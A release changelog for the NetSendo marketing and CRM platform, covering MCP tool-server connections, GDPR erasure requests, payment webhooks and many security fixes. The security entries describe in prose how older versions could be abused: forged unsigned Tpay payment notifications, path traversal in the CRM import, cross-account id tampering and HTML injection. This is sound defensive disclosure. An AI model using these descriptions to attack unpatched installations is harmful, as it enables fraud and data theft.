**Release date:** 2026-12-28

### Added

- **Marketplace: Aderlo Cloud, Telofia and Voxiora.** Three services that have a tool server of their own now have a page under *Marketplace*: what the server offers, how to connect it, the server address to copy and links to the service. Aderlo Cloud is hosting (mailboxes, domains and DNS, files, databases, backups); Telofia and Voxiora are AI phone assistants (calls and transcripts, outbound calls, SMS, contacts, appointments, the assistant's settings and knowledge).
  - *Connect* opens *NetSendo Brain → Tools* with the address filled in. The link carries a key, never an address, and the tools page knows the three addresses itself.
  - Connecting needs GOLD and `BRAIN_TOOLS_ENABLED=true`, as before; without them the page says so. What works is unchanged: you connect, set a level for each tool and try the reading ones by hand. Brain does not use connected tools on its own yet.
  - Telofia and Voxiora accept an outbound call or an SMS only when the request confirms that the person agreed to be contacted this way; the pages say so.
  - Guide: [`docs/BRAIN_TOOL_CONNECTIONS.md`](docs/BRAIN_TOOL_CONNECTIONS.md). Covered by `tests/Feature/MarketplaceToolServersTest.php`.

### Fixed

- **Three addresses no longer answer with a server error.** `/groups/{id}`, `/external-pages/{id}` and `/crm/contacts/{id}/edit` were declared without any code behind them and answered 500. Nothing in the panel links to them; they now answer "not found". `tests/Feature/RoutesHaveHandlersTest.php` fails when a declared route has no code.
- **Checking a tool server's address no longer writes a deprecation notice to the log** on PHP 8.5.

## [2.14.0] – Sales results, one-to-one mail, Brain tools, erasure requests - 2026-12-28

**Release date:** 2026-12-28

### Security

- **The Tpay notification address takes only notifications signed by Tpay.** `POST /webhooks/tpay` checked the JWS signature and the md5 sum only when a request carried them, so a request with neither was taken for a payment notification and could mark a waiting transaction as paid. A notification is now processed only when its `X-JWS-Signature` verifies against Tpay's certificate and its `md5sum` matches the security code from *Settings → Tpay*. Anything else answers `FALSE` with HTTP 400, is written to the log and leaves the transaction as it was. Only the signed body is read, not the query string, and the signing certificate is taken only from Tpay's certificate folder (`https://secure.tpay.com/x509/…`).
  - Tpay signs every notification and puts the md5 sum in it, so payments are confirmed as before. The security code must be set in *Settings → Tpay*, as it already had to be for the notifications Tpay sends.
  - Covered by `tests/Feature/TpayWebhookSignatureTest.php`.
- **A preferences link works only for the person it was sent to.** The preferences page checked that a request carried a valid link, but not whose link it was. A person holding the link from their own message could unsubscribe any other subscriber of any account on the instance from their lists, change that subscriber's language, or have a deletion request filed for them; nothing was deleted without the confirmation sent to that subscriber's own address. Saving the page and asking for deletion now take only the preferences link of the same subscriber.
- **The CRM import reads and removes only the file its user uploaded.** The import step took the path of the uploaded file from the browser unchecked and deleted the file under it at the end, so a signed-in user could point it at another file on the server. It now takes only a file that the same user uploaded in the preview step; any other path (another folder, another user's upload, a path with `../`) gets the "file has expired" answer, and nothing is read or deleted.
- **Uploaded files are named after their content.** In CardIntel, the media library and the template builder the extension of a stored file now follows from the detected type of the file and comes from a fixed list, and CardIntel checks the detected type only. The accepted formats are the same: CardIntel takes JPG, PNG, WebP, HEIC, HEIF and PDF, including phone photos that arrive without a recognised type. A card whose scan could not be recorded no longer leaves its file on the server.
  - `uploads:quarantine-scripts` runs every hour and moves files with an extension no upload should have from the public upload folders to `storage/app/private/quarantine`. It goes by the extension only, deletes nothing and writes each move to the log; `--dry-run` only lists the files.
  - The bundled nginx configuration serves `/storage` as plain files only and sends a policy with them that stops scripts; logos in pages and messages look as before. Installations keep their own copy of `docker/nginx/default.conf`: take the new one when you update ([how](DOCKER_INSTALL.md)). The change in the application works without it.
- **Tool servers must be on `https` and on a public address**, and so must their sign-in servers. An address is checked before NetSendo connects to it, the connection goes to the checked address (behind an outbound proxy, `HTTPS_PROXY`, the proxy makes it), and requests that carry a token or client secret do not follow redirects. `BRAIN_TOOLS_ALLOW_PRIVATE_HOSTS=true` also allows servers on a private network; over plain `http` these work only with an access token or without a login, because signing in through the browser needs `https`. Access tokens, refresh tokens and client secrets are encrypted in the database and are never sent back to the browser.
- **Dependencies updated to releases without published advisories, all within their current major versions.** The weekly *Dependency Audit* reported advisories for locked PHP and JavaScript packages. Only the lock files changed; `composer.json` and both `package.json` files are as they were.
  - PHP: `laravel/framework` 13.43.0 → 13.49.0, `guzzlehttp/guzzle` 8.6.0 → 8.9.1 (with `guzzlehttp/psr7` 3.8.0 and `guzzlehttp/promises` 3.3.0), `egulias/email-validator` 4.0.5 → 4.0.7, `league/commonmark` 2.10.7 → 2.12.0, `league/csv` 9.29.0 → 9.31.1, `nesbot/carbon` 3.15.1 → 3.17.0, `symfony/http-foundation`, `symfony/http-kernel` and `symfony/routing` 7.4.23 → 7.4.27, `symfony/mime` 7.4.22 → 7.4.27, `symfony/mailer` and `symfony/error-handler` 8.0.15 → 8.1.15.
  - Panel frontend: `vue-i18n` 11.4.18 → 11.4.29, `axios` 1.21.0 → 1.22.0, `vite` 8.3.6 → 8.3.8.
  - MCP client and the connector's tool engine: `axios` 1.21.0 → 1.22.0, `hono` 4.13.16 → 4.13.28, `cross-spawn` 7.0.6 → 7.1.2, and for development `vite` 8.3.6 → 8.3.8.
  - `composer audit` and `npm audit` (`src/`, `mcp/`) report no known vulnerabilities.

### Added

- **CRM: one-to-one correspondence.** An email sent from a contact's card now has a thread on that card. A customer's reply appears there too (it used to be cut to 300 characters) when the sending mailbox has a reply inbox set up; it is shown without its quoted history, and the whole message is one click away. Every message you send shows whether it was sent, is waiting or failed.
- **"Do not write" flag** on a person. It warns before a manual one-to-one email and does not change list subscriptions.
- **Tpay products have the Sales Funnels tab.** *Tpay products → Sales Funnels* works like the tab of Stripe and Polar products: choose a funnel for a product and take the code of its "buy" button, which was refused for Tpay products before.
- **Sales ledger: every payment is recorded once, on every licence plan.** Stripe, Polar and Tpay payments enter the revenue records the moment they are registered; until now only the Brain schedule (GOLD) copied payments there. A new command, `sales:sync-ledger`, runs every five minutes as a safety net: it adds payments no notification wrote and links buyers who became contacts after paying. Its first run after the update reads all earlier transactions once; `sales:sync-ledger --all` repeats that.
- **Refunds are entries of their own.** A partial refund lowers the revenue by its own amount and stays credited to the e-mail that led to the sale. A repeated notification does not book it twice, and the refunds of a sale never exceed it.
- **Shops can report refunds and the order's currency.** Without a refund number, two refunds of the same amount for one order count as one; a refund of an order NetSendo does not know is answered with `refund_recorded: false`.
  - `POST /api/webhooks/purchase` accepts `event: refund` with `data.order_id`, `data.value` and optional `data.refund_id` and `data.currency`. A refund in another currency than its order is not booked and is written to the log.
  - `POST /webhooks/woocommerce` accepts `currency` (three letters; `PLN` without it) and the event `order_refunded` with `order_id`, `refund_total` and optional `refund_id`. An order with an unusable currency code still saves the contact, but its sale is not booked and is written to the log.
  - `POST /webhooks/shopify` records the sale of `orders/paid` and the money given back in `refunds/create`. Test orders are left out. An order whose sale is recorded but whose contact cannot be saved (no e-mail, no `netsendo_list_id` or a list the account does not have) is answered with HTTP 200, `sale_recorded: true`, `contact_saved: false` and the reason in `message`, because Shopify removes a webhook that keeps failing.
- **A tab with the requests to erase personal data (GDPR).** *Contacts → Erasure requests* keeps a register of the account's requests: those a person sends from the preferences page, those carried out from the subscriber list with the "forget" checkbox, and those that reached you by email or phone and that you add by hand. Each open request shows its deadline, one month from the day it was made, and the menu shows how many requests are open. A request can also be dismissed with a reason. A person who confirms the request from the email is erased at once, without waiting for you, also when you have dismissed the request in the meantime. You get a notification in the panel when a person asks, and another when they confirm and their data has been erased. The tab is visible to the account owner only.
  - **What is erased**, in the whole account, including the lists of team members: subscriber entries with their lists, tags, fields and sending history; CRM tasks and contact history; messages exchanged only with this person; form submissions; webinar registrations with their chat; Calendly bookings; devices, visited pages and events; automation entries; and business cards with their photos. The address goes on the suppression list, so that it does not come back with an import. Before you confirm, a window shows how many of each were found.
  - **In the background, right after**: entries in logs and notifications and export files that hold the address are cleaned up. A CRM task with no contact and no deal whose title, description or notes hold the address is deleted when it holds no other address; when it holds one, the task stays, the person's address in those texts is replaced by `[…]` and it is taken off the guest list. The Google Calendar events and Zoom meetings of the erased tasks are removed. This needs the queue worker and the scheduler. The row says while the clean-up is in progress, and for how many tasks an event or meeting could not be removed: remove those by hand.
  - **What stays**: payments and accounting records, and the deals and companies in the CRM. The address stays on the suppression list and in this register.
  - **Not searched by the program**: notes and tasks of other contacts, deals and companies, the knowledge base and plans of Brain, and the log files of the server. Conversations with Brain are not removed either: the window shows how many hold the address, and the completed row gives the number, so you also learn it when the person confirmed by email. Each conversation can be deleted only by the person who held it.
  - Data in external services and in backups has to be erased separately.
- **Erasures made before the register are listed in it.** The update enters every address that the suppression list holds as a GDPR erasure. What those erasures left behind and can still be matched by the address is cleaned up in the background. An address that is still in the account is not touched, and neither is the address of a user of the account or of one of its mailboxes: it appears under *To handle* and waits for you. Before you erase such an address, the window warns you that the log and notification entries that mention it will be removed too.
- **Brain: connections to external tool servers (GOLD, off by default).** With `BRAIN_TOOLS_ENABLED=true` the account owner can connect a Model Context Protocol server under *Brain → Tools*: by signing in on the server (OAuth with PKCE; NetSendo registers itself as a client where the server allows it, otherwise you enter your own client ID and secret), with a pasted access token for a server that offers no sign-in, or directly for a server without a login. NetSendo lists the server's tools. Every new tool is off until the owner saves a level for it (reads, changes, sends, irreversible), with at most 40 switched on per account. A tool saved as reading can be tried by hand. The owner is told in the panel, and on Telegram if it is connected, when a connection needs a new sign-in, fails three times in a row or a tool's definition changes. Guide: [`docs/BRAIN_TOOL_CONNECTIONS.md`](docs/BRAIN_TOOL_CONNECTIONS.md).

### Changed

- **NetSendo is described as AI sales bots for email and SMS.** The README, the installation guide, the descriptions of the packages and of the Docker image, and the page description of the panel use the new wording. Nothing in the behaviour changes with it.
- **A single SMS sent through the API (`POST /api/v1/sms/send`) is recorded for the contact.** It appears in the contact's message history, and `GET /api/v1/sms/status/{id}` counts it as `pending` while it waits to be sent. It does not count as sent e-mail.
- **The logs hold fewer personal data.** The lines NetSendo writes to its application log about contacts carry their ID instead of the address or phone number. The web server's access log no longer records query strings or referrers and hides addresses in the path; its error log still holds the whole request line. An installation that keeps its own copy of `docker/nginx/default.conf` has to replace it to get this.
- **Export files are removed after 48 hours, and files of abandoned CRM imports after 24 hours**, by the daily maintenance. Download an export within that time.
- **The campaign audit and the campaign advisor no longer read one-to-one emails**, only campaigns.
- One-to-one emails sent from a contact's card are listed in the contact's correspondence, not among campaigns or in message search.
- The email window on a contact's card says when replies to the chosen mailbox cannot appear in the correspondence, because it has no reply inbox set up.
- Thread content is kept for 12 months after the last message and is deleted together with the person; after a bulk delete of people, their threads are removed by the next daily clean-up. This does not cover what the CRM activity history keeps: the subject of a sent email and a 300-character excerpt of a reply.
- Merging duplicate contacts in list hygiene moves their one-to-one correspondence to the record that is kept.
- Expired threads are removed by a new daily task, `direct-mail:prune`, which runs with the existing scheduler. The retention period in months is set with `DIRECT_MAIL_RETENTION_MONTHS` (12 by default; 0 keeps threads until the person is deleted), and `DIRECT_MAIL_REPLY_MATCH_DAYS` (30 by default) sets for how many days after your last email a reply that does not name it still joins its thread.
- **On a team account the owner's revenue figures include the team members' sales**: in the Brain panel, the weekly digest, Brain goals and the revenue agent. A team member still sees their own. Revenue per thousand e-mails counts the sends of the same people. A Brain goal on revenue that is already running keeps the starting value measured the old way.
- **A shop order respects what the buyer had chosen.** With the WooCommerce and Shopify webhooks an order put every buyer on its list as active. The contact and the sale are saved as before, but:
  - A buyer who unsubscribed from the list of the order, or bounced on it, stays so, and an inactive person stays inactive. The same goes for a new Shopify customer (`customers/create`).
  - An order takes the buyer's address off your blocklist, as a sign-up form and a Calendly booking do, and they join the list of the order. An order placed before the address was blocked does not lift the block, and a blocked address joins no list.
  - `POST /webhooks/woocommerce` accepts the date of the order in the optional field `order_date`; without it the order counts as placed now. For Shopify the order's own `created_at` is used.
  - Covered by `tests/Feature/ShopBuyerOptOutTest.php`.
- **Funnel goal values are kept apart from payments** and no longer count as revenue.
- **A partial Stripe refund is reported as partial.** The `stripe.payment_refunded` webhook carries the sum refunded so far in the new field `amount_refunded`, and its `status` is `refunded` only when the whole payment has been returned; for a partial refund it is now `completed` (it was `refunded`), so an integration that reacts to `status` should read `amount_refunded`. A repeated Stripe notification is no longer passed on. The affiliate commission is taken back only when the whole payment is refunded.
- **A payment for an archived product is treated as a payment for that product**: its sales funnel runs and the outgoing webhooks carry its name.
- **The Calendly webhook takes only deliveries signed by Calendly, each for its own connection.** Every connection now has a signing key of its own, kept encrypted, and a delivery is processed only when it is signed with that key and not older than 5 minutes. Anything else answers 401, is written to the log and changes nothing.
  - **Connections made before this version are renewed by themselves** within five minutes of the update, from the scheduler (`calendly:renew-webhooks`), because their key was not kept and Calendly does not return it. NetSendo sets up a new webhook in Calendly, then removes the old one; settings and bookings stay as they are. Bookings made between the update and the renewal are not taken.
  - A connection that could not be renewed, for example because its access to Calendly was revoked, is marked *Needs renewing* in *Settings → Calendly* and has a *Renew the connection* button. NetSendo tries again after an hour, notifies the user in the panel if that fails too, and then tries once a day. If the scheduler does not run, use the button.
  - A webhook that delivers to another host than `APP_URL` is left as it is, so that a copy of the database on another server does not take over the bookings: renew it with the button.
  - Connecting a Calendly account that is already connected renews that connection, with its settings and bookings, instead of adding a second one. Use it when the access to Calendly was revoked.
  - *Check the webhook* also replaces a webhook that Calendly has switched off, which it reported as active. A connection switched off by a failed token refresh works again after the next successful one.
  - The column that holds the key is widened by a migration.
  - Covered by `tests/Feature/CalendlyWebhookSignatureTest.php`.

### Fixed

- **Deleting a CRM task by hand no longer fails when Google answers with an error.**
- **The WooCommerce and Shopify webhooks accept an API key.** `POST /webhooks/woocommerce` and `POST /webhooks/shopify` looked the bearer key up in columns the API key table never had, so since they were added every call that carried a key ended in a server error and no order reached the list or the revenue records. Both now check the key the way the REST API does: it must exist and must not be expired, and it shows as used in the key list. The key needs the `subscribers:write` permission, as `POST /api/v1/subscribers` does; a key without it answers 403. Refusals have the REST API's shape (`error` and `message`).
- **Orders from the NetSendo for WooCommerce plugin reach NetSendo (plugin 1.2.0).** The plugin named the list in a way the API did not accept, so every order was refused; it marked the order as sent all the same and the shop owner saw nothing. The plugin now reports orders to `POST /webhooks/woocommerce`: a paid order puts the buyer on the list and its sale in the sales ledger, once and in the currency of the order, however many products it has. Update the plugin from *Marketplace → WooCommerce*.
  - **Shops that still have plugin 1.1.1 or older need no change for paid orders**: NetSendo now takes them as those versions send them. These versions do not state the currency, so it is that of the shop connected in the WooCommerce settings under the same address, or PLN. **A shop that sells in another currency, for example in euro, and is not connected there has its amounts recorded as PLN**: connect the shop or update the plugin, which states the currency itself. Sales already recorded keep their currency. Unpaid orders from these versions are still refused, because they report every order as unpaid just before the payment.
  - **Refused orders**: an order is marked as sent only when NetSendo has taken it. Otherwise the plugin sends it again after 5 minutes, 1 hour, 6 hours, 1 day and 2 days, and writes the reason in the notes of the order. Orders from before the update are not sent again.
  - **Unpaid orders** are reported 30 minutes after the checkout, and only if they still need payment, the buyer has not paid another order since and the order does not wait for a bank transfer. This works with the block checkout too. A buyer who pays leaves the list for unpaid orders, unless they had signed up to it themselves, and the funnels that this list started end for them.
  - **Refunds** made in the shop lower the recorded sale.
  - `POST /webhooks/woocommerce` accepts `shop_url`, which tells apart orders of the same number from two shops of one account, and, for `order_completed`, `unpaid_list_ids`: the lists the buyer leaves. An `order_pending` now has the source `woocommerce_unpaid` in the list membership and in outgoing webhooks.
  - Covered by `tests/Feature/WooCommercePluginTest.php`, which runs the plugin itself, and `tests/Feature/WooCommercePluginPackageTest.php`.
- **The Shopify webhook saves the buyer.** Behind the key check it searched contacts by a list column that was removed when a contact could join several lists, so orders and new customers would still have failed. The buyer is now saved as a contact of the key owner's account and added to the list, which starts the list's autoresponders and automations; a contact the account already has is reused instead of duplicated.
- **Notifications from the Tpay sandbox are accepted in sandbox mode.** The sandbox signs with its own certificates (`secure.sandbox.tpay.com`), which were compared with the live ones, so every sandbox notification was refused. In sandbox mode the sandbox's certificates are trusted, and only they; a live account still takes only notifications signed for the live environment.
- **CRM: sending an email from a contact's card failed with a server error** and nothing was sent. The email now goes through the same path as individual emails from the API.
- **CRM: an email from a contact's card ignored bounced addresses and the suppression list.** Both now block the send; an unsubscribed person needs a confirmation.
- **Payments: a Stripe, Polar or Tpay payment could be linked to a subscriber of another account** with the same email address.
- **Sales funnels: the purchase tag was never applied.** A funnel's purchase tag is now attached when the buyer is a subscriber of the funnel's account (a funnel with a target list adds them first), so tag-based automations and webhooks fire for new purchases. Earlier purchases are not tagged retroactively.
- **Tpay products: a product could be linked to a sales funnel of another account** through a crafted request. A product now accepts only a funnel of its own account.
- **A sales funnel can be assigned to a product.** In *Stripe products* and *Polar products → Sales Funnels*, choosing a funnel for a product did nothing: the page reloaded and the product was back on "No funnel", so the buy button code and the funnel's thank-you page could not be used with any product, and no buyer was ever added to a funnel's list. The choice is now saved and can be cleared again with "No funnel"; a save that fails is reported under the product instead of a silent reload. A product can only get a funnel of its own account (new `POST /settings/sales-funnels/assign`). After a Stripe or Tpay payment the buyer is added to the funnel's list; a Polar payment does not do that yet, and the funnel's purchase tag is not applied yet.
- **The Sales Funnels tab of Polar products shows each product's price**, and the funnel list counts Tpay products as well.
- **A Tpay product can be added from the panel.** The product form never sent the product type, so every save was refused without a message and the window stayed open. The price is now typed in whole currency (99.50) and kept in grosze like everywhere else: before, a typed "99" made a product for 0,99 PLN while the list showed "99.00 zł". A refused save is shown in the form, the product list and the transactions window show the real amounts, and "Product active" is respected when a product is created.
- **A Tpay product takes only a funnel of its own account.** The product form accepted the number of any account's funnel.
- **Forms in the panel accept only rows of the signed-in account.** Many forms checked only that a posted id exists somewhere on the instance, so a signed-in user could post the id of another account's row and have it saved or used. Each of these ids is now checked against the account, the way the API already did; the entries below list them by area.
- **Campaigns: tracked link actions, CRM recipients, template and tags.** A tracked link could subscribe the person who clicks it to another account's list (or unsubscribe them from a list not shared with a team member), another account's CRM contacts could be added as recipients and read on the edit page, and any account's template or tags could be attached. Lists must be ones the user can reach, CRM contacts the account's, the template the user's own or a public system one, tags the user's own.
- **SMS: provider, list group, tags and parent list.** An SMS campaign could be saved with another account's SMS provider and was then sent through that gateway. An SMS list could be put into another account's group, given its tags, or synced into its list as the parent list.
- **Contact lists: group, tags, parent list and default SMS provider.** A list could be put into another account's group or given its tags, synced into another account's list as the parent list (every sign-up through the list API then landed on that list too), or set to send SMS through another account's provider. A team member can still save a shared list whose parent list is not shared with them.
- **Team: a new team member can only be given the account's own lists.** Creating a team member accepted any list id in the list permissions, which gave the new member access to another account's list and its subscribers. Changing the permissions later was already checked.
- **CRM: company, contact, deal, pipeline, stage and owner.** A contact, deal or task could point at another account's company, contact, deal, pipeline or stage: the other account's record was shown to the user, and the deal appeared on the other account's board. The owner of a contact, deal or task, and the default owner of contacts created from Calendly bookings, must now be the account owner or one of its team members (any user of the instance was accepted, and received the task and deal notifications).
- **Media and brands: brand, folder and logo.** A file could be uploaded or moved into another account's brand or folder, and a brand could take another account's file as its logo.
- **Subscribers: the tag set of a subscriber takes only the user's own tags.** Setting the whole tag set of a subscriber accepted any account's tags and showed their names; adding and removing single tags was already checked.
- **Visit tracking: `link-visitor` only links visits of the subscriber's own account.** The public endpoint tied the visits of a browser to any subscriber id, whichever account the visits were recorded for, so page-visit automations of one account could be run on another account's subscriber.
- **Tpay products: a product can only use a sales funnel of the same account.** A purchase of a product pointing at another account's sales funnel added the buyer to that account's list.
- **Campaign architect: a plan takes only the user's own lists.** The lists of a plan were checked for existence only (and not at all when a plan was updated): a plan stored another account's list name and subscriber counts, its export attached that list to the messages it created, and the audience preview answered for any list.
- **Deliverability Shield, mailboxes and templates.** A domain could be linked to another account's mailbox and the quick inbox check read that mailbox's provider and sender domain; a Gmail mailbox could be created on another account's Google integration; a template could be put into another account's category.
- **Webinars: lists and chat sessions.** The registration, clicked and attended lists of a webinar must be the host's own (registrants and viewers could be added to another account's list, and the webinar mails went out through that list's mailbox). The chat import of an automated webinar takes only sessions of the host's own webinars (it copied the viewers' messages of any session), and host messages and reactions only a session of the same webinar.
- **Funnels: trigger list and trigger form.** A funnel, also one created from a template, could name another account's list or form as its trigger; the funnel pages and the API then returned that row in full.
- **Funnels: the email and the lists of a step.** The funnel builder stored the email of a step as it was sent and showed it back, and a running funnel used whatever a step held: another account's email was sent through that account's mailbox (also as a reminder), and the "copy to list" and "move to list" actions put the subscriber on another account's list. The builder now refuses another account's email, and a running funnel skips an email or a list that is not the funnel owner's own, which also covers steps saved earlier, through the API or from a template.
- **Automations: every row an action names.** The ids in a rule's actions are stored as they are sent, and the actions used whatever row they named: another account's email was sent, its list filled, its tag and funnel applied, its CRM contact, deal and pipeline stage changed, and a user of another account made the owner of a deal or a task. Every row an action names is now looked up within the rule's own account, and an owner must be a user of that account.
- **Webinar room: a chat message or a product in the address must belong to the webinar.** Pinning, hiding, approving, answering, liking or deleting a chat message, and editing, pinning or deleting a product, checked only the webinar in the address, so the host of one webinar could act on a message or product of any other webinar. Reactions and the viewer count of a webinar are now limited to its host as well.
- **Affiliate program: bulk approval and the row an offer links to.** Approving commissions in bulk took any commission ids, another program owner's included. An offer could link to another account's funnel, landing page or Stripe/Polar product, which showed its name and, for a Stripe product, credited that account's sales to the offer.
- **Sign-up forms: co-registration lists.** The additional lists of a sign-up form were stored unchecked, so every sign-up through the form also landed on another account's list. The lists must now be the user's own, and a sign-up ignores lists of another account that a form saved earlier still names.
- **Calendly: tags added by a booking.** A booking attached whatever tag the integration's settings named; like lists, tags must now belong to the integration's own account.
- **System e-mails and system pages: the list filter.** The listings took any list id from the address and showed that list's own e-mail and page texts; an id that is not one of the user's lists now selects none.
- **Subscribers and lists: custom field values and the page shown after sign-up.** The subscriber form stored a value for any custom field id it was sent, so a subscriber could carry a value of another account's field and show its name. A list's settings store the external page shown after sign-up as sent, and the public form redirected to whatever page it named. Only the user's own fields are stored, and only the list owner's own page is used.
- **Inbox simulation, webinar announcements and webinar products.** Four ids that were stored without an account check, although nothing read them back: the campaign of an inbox simulation, the session of a webinar announcement (now a session of that webinar) and the Stripe and Polar product of a webinar product (now the host's own).
- **CRM: the task reminder e-mail prints the task title as text.** The title was put into the e-mail as HTML; a title can come from outside the panel (the name of a person who booked a meeting, a placeholder filled by an automation), so markup in it reached the user's inbox.
- **Revenue import no longer stalls** after a few hundred transactions of one gateway, and a payment confirmed later than the ones created after it is no longer skipped.
- **A repeated Stripe notification no longer creates a second transaction**, and the outgoing webhook, the sales funnel and the affiliate commission run once per purchase. The update removes repeated transactions of one checkout session together with their revenue entries, keeps the oldest and writes the removed numbers to the log. A notification that could not be saved is answered with an error, so Stripe sends it again.
- **A partial Stripe refund no longer marks the whole payment as refunded**, and refunds of subscription payments are matched to their payment (for payments registered from this version on). Partial refunds from before this version were saved as refunds of the whole payment and the exact sum is not known, so they keep counting as such; if the payment was already in the revenue records, revenue drops by its whole amount after the update.
- **Buyers in Stripe payments, Tpay payments and the revenue records are matched to contacts of the same account only.** Stripe and Tpay payments looked the buyer's address up across all accounts of the installation and could link a stranger's contact, which the revenue records took over. On a team account a contact of any team member is found, not only the product owner's.
- **The dashboard lists only your own campaigns.** *Recent campaigns* and *Scheduled* on the dashboard took the newest messages of the whole instance, so on an instance with several accounts every dashboard showed the other accounts' message subjects, list names and rates. Both now show the signed-in user's own messages, the same ones as the message list.
- **A CRM contact can only be created on a subscriber of the same account.** The `subscriber_id` sent when creating a contact was checked for existence only, so a crafted request could create a contact on another account's subscriber and then read that person's data in the CRM. Such a request is now refused; team members create contacts on the subscribers of the account they belong to, as before.
- **Funnel goal and task webhooks pick the subscriber of the funnel's account.** `POST /api/funnel/goal/convert`, `POST /funnel/task/complete` and `GET /funnel/task/status` looked the person up by the address alone and took the first match on the instance. When two accounts had a subscriber with the same address, a conversion for the newer account's funnel was refused as "not enrolled", and a task was stored for, or read from, the other account's subscriber. The subscriber is now the one of the account that owns the funnel; without a funnel, a task is completed in every active funnel the address is enrolled in, each for its own subscriber. An address the funnel's account does not have answers 404 (`Subscriber not found`), and the goal webhook no longer tells, through a validation error, whether an address exists elsewhere on the instance.
- **A Polar payment for a product NetSendo does not have is no longer booked on the first account.** Polar is connected once for the whole instance, so its webhook can report a checkout, an order or a subscription for a product no account here has. Such a payment was stored as a transaction of the user with id 1, with the buyer's name and address, and sent to that account's outgoing webhooks. It is now left out, and a warning in the log (`Polar payment skipped: unknown product`) names the event and the Polar product, without the buyer's data. An event that names no product at all is treated the same way; before, it was booked on any product whose Polar ids were never saved.
- **The Polar webhook accepts the deliveries Polar sends.** Polar signs a delivery the Standard Webhooks way: the headers `webhook-id`, `webhook-timestamp` and `webhook-signature`, the last one `v1,` followed by the base64 HMAC-SHA256 of `{webhook-id}.{webhook-timestamp}.{body}`. NetSendo waited for a `Polar-Signature` header with a hex digest of the body, which Polar does not send, so a real delivery was answered 400 (`Polar webhook: missing signature header` in the log) and nothing was recorded. The signature is now checked as documented, with both kinds of key (a secret generated from 8 September 2026 is base64-decoded after `whsec_`, an older one is used as it is), and a delivery whose timestamp is more than five minutes from the server's clock is refused, so a captured one cannot be replayed. A refused delivery is answered 403.
- **A Polar sale is recorded once, by the paid order.** `checkout.updated` stored a completed transaction on every update of a checkout, also while the buyer was still filling it in, `order.paid` stored another one for the same purchase and `subscription.created` a third for a subscription, before the first payment went through. Only `order.paid` records a sale now (Polar sends it once the order is fully processed and paid): one transaction per Polar order, as a one-time purchase, the first payment of a subscription or a renewal, depending on the order's `billing_reason`. Checkout, subscription, customer and benefit events are acknowledged and record nothing. The outgoing webhook events `polar.checkout_completed` and `polar.subscription_created` are no longer sent; `polar.order_paid` and `polar.order_refunded` are.
- **The amount of a Polar sale is what the buyer paid.** The order has no `amount` field, so every order was stored with 0. The amount is now the order's `total_amount` (after discounts, with tax), like for Stripe, and the checkout's deprecated `product_price_id` is no longer read.
- **A Polar retry or redelivery changes nothing.** Polar repeats a delivery with the same `webhook-id` and the same order. An order that is already recorded is left as it is (a paid order redelivered after its refund no longer turns the sale back to completed) and is not sent to outgoing webhooks again; the same holds for a refund that is already applied. A delivery that arrives while an earlier attempt of it is still running is answered 409, and a delivery that could not be processed is answered 500 instead of 200, so Polar sends it again instead of the payment being lost.
- **A Polar refund marks its own sale.** `order.refunded` carries the order itself, whose number is `id`; NetSendo looked for `order_id`, found none and marked a transaction that had no order number as refunded, whichever account it belonged to. The refund now finds the sale by the order's number and touches nothing when there is none. A partial refund keeps the sale completed and stores the refunded sum with the order's data; only a full refund marks it refunded. In the revenue records a refund includes the tax, which Polar states apart from the refunded amount.
- **The buyer of a Polar sale is linked among the subscribers of the product's account (its team included),** not to the first subscriber with that address on the instance, and Polar events no longer write the buyer's name, address or e-mail to the log.
- **The list of all Polar transactions works.** `GET /settings/polar-products/all-transactions` called a relation the user model does not have and answered 500 for everyone. It now returns the Polar sales of the signed-in account, newest first.
- **Opening the emailed confirmation link no longer erases anything.** The link a person gets after asking on the preferences page to have their data erased did it as soon as it was opened, and mail scanners open the links in messages, so data could be erased without the person's decision. The link now opens a page with a button, and only the button erases the data.
- **The emailed deletion link erases the address it was sent to.** The link stood for one subscriber entry. When that entry was gone, for example together with a removed team member, the person got a "not found" page and their data under other users of the account stayed; when the address of the entry had been corrected, the link erased the new address instead of the one it was sent to. The link now stands for the request, and its button erases the address of the request in the whole account. Links sent before the update keep working for their 24 hours as long as the subscriber entry exists.
- **A deletion request is not lost when its confirmation email cannot be sent.** When sending failed, or the account had no contact list to send from, the person still read that an email was on its way and nobody else learned about the request. The person now reads that the request was recorded and that no email could be sent, and the request waits for the account owner in the *Erasure requests* tab.
- **The deletion pages and email speak the person's language and say what is kept.** The email with the confirmation link, the page shown after asking and the page shown after the deletion were always in English, and they said that all data is deleted. They are now in the person's language (Polish, English, German or Spanish), and the page with the button and the page after the deletion say what stays: sales and payment records, and the address in the register of requests and on the suppression list. The window for deleting a subscriber in the panel says it too. Pages and emails you have customised are shown as before, with one exception: a deletion link that is invalid or has expired has a page of its own now, so a customised unsubscribe error page is no longer shown for it.
- **A team member added later gets the addresses erased from the account** on their own suppression list, so that their imports cannot bring those people back.
- **File imports skip addresses on the suppression list.** Only the import over the API and MCP checked the list, so a person who had been erased, or whose address was put on the list for another reason, could come back with a file imported on the subscriber screen. That import and the one in the CRM now leave such rows out: the subscriber import shows them in the preview as "address on the suppression list" and counts them with the skipped rows, and the CRM import counts them as skipped. The list of the user whose contacts are being imported decides; for the CRM that is the account owner.
- **Erasing a person also removes their CRM history.** The right-to-be-forgotten deletion (from the subscriber's page in the panel, or through the confirmation link a person gets from the preferences page) removed the subscriber and the CRM contact, but the contact's activities stayed in the database: notes, call notes, subjects of sent mail and excerpts of replies, and *Recent activities* on the CRM dashboard kept listing them. Erasure now deletes them, also for a contact that had been removed from the CRM before; both ways of erasing run the same code. A one-off migration removes what earlier erasures left behind, that is the activities of contacts whose row no longer exists. A contact that was only removed from the CRM keeps its history, and so do deals and companies.
- **The CRM import works.** *CRM → Import* stored the uploaded file in one folder and looked for it in another, so every import ended with "file has expired" and no contact was added. Contacts from the file are now added or updated as chosen on the page.
- **Uploads that were never imported do not stay on the server.** Nothing removed the files left by the CRM import preview, including those from every import that failed for the reason above. Each new upload now removes the ones older than 24 hours, and so does the daily maintenance.
- **An event reaches a webhook once, whatever the endpoint answers.** The delivery log keeps the first 1000 characters of the answer, but the cut counted bytes, so it could split a Polish or other non-ASCII letter in half. MySQL then refused the log row, the delivery counted as failed, and the queue sent the event the endpoint had already accepted again, three times in all. The same happened with an answer that was not UTF-8, and with an account webhook whose address was longer than 500 characters. This applied to the webhooks of the account and of a list. The answer is now cut by letters, bytes that are not UTF-8 show as `?`, and a long address is shortened in the log only.
  - A log row that cannot be written no longer changes the result: a delivered webhook stays delivered and is not sent again, and a failed one adds one to the webhook's failure count, not two for each of three attempts. The reason goes to the application log without the subscriber's data.
